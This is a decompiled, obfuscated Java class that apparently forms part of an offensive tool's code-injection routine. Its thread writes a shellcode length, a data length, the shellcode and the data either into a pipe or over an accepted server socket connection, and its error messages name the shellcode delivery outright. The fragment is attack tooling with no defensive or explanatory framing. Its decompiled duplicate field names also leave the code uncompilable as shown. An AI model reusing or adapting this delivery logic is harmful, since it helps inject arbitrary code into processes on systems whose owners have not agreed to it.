import java.io.OutputStream;
import java.net.ServerSocket;
import java.net.Socket;

/*
 * Duplicate member names detected
 */
final class ix
extends Thread {
    private final /* synthetic */ long a;
    private final /* synthetic */ cb a;
    private final /* synthetic */ byte[] a;
    private final /* synthetic */ byte[] b;
    private final /* synthetic */ byte[] c;
    private final /* synthetic */ byte[] d;
    private final /* synthetic */ ServerSocket a;

    ix(long l, cb cb2, byte[] byArray, byte[] byArray2, byte[] byArray3, byte[] byArray4, ServerSocket serverSocket) {
        this.a = l;
        this.a = cb2;
        this.a = byArray;
        this.b = byArray2;
        this.c = byArray3;
        this.d = byArray4;
        this.a = serverSocket;
    }

    public final void run() {
        if (fy.h()) {
            if (!fj.a(this.a)) {
                fj.b(this.a);
                this.a.b(null, new RuntimeException("Failed to connect shellcode send pipe"));
                return;
            }
            if (!fj.a(this.a, this.a, 4)) {
                fj.b(this.a);
                this.a.b(null, new RuntimeException("Failed to write shellcode length"));
                return;
            }
            if (!fj.a(this.a, this.b, 4)) {
                fj.b(this.a);
                this.a.b(null, new RuntimeException("Failed to write data length"));
                return;
            }
            if (!fj.a(this.a, this.c, this.c.length)) {
                fj.b(this.a);
                this.a.b(null, new RuntimeException("Failed to write shellcode"));
                return;
            }
            if (!fj.a(this.a, this.d, this.d.length)) {
                fj.b(this.a);
                this.a.b(null, new RuntimeException("Failed to write data"));
                return;
            }
            fj.b(this.a);
            return;
        }
        try {
            Socket socket;
            this.a.b = socket = this.a.accept();
            OutputStream outputStream = socket.getOutputStream();
            outputStream.write(this.a);
            outputStream.write(this.b);
            outputStream.write(this.c);
            outputStream.write(this.d);
            socket.close();
            this.a.close();
            return;
        }
        catch (Exception exception) {
            if (!this.a.a && exception.getMessage() != null && !exception.getMessage().contains("Socket closed")) {
                exception.printStackTrace();
            }
            if (!this.isInterrupted()) {
                this.a.b("Failed to write shellcode", exception);
            }
            return;
        }
    }
}
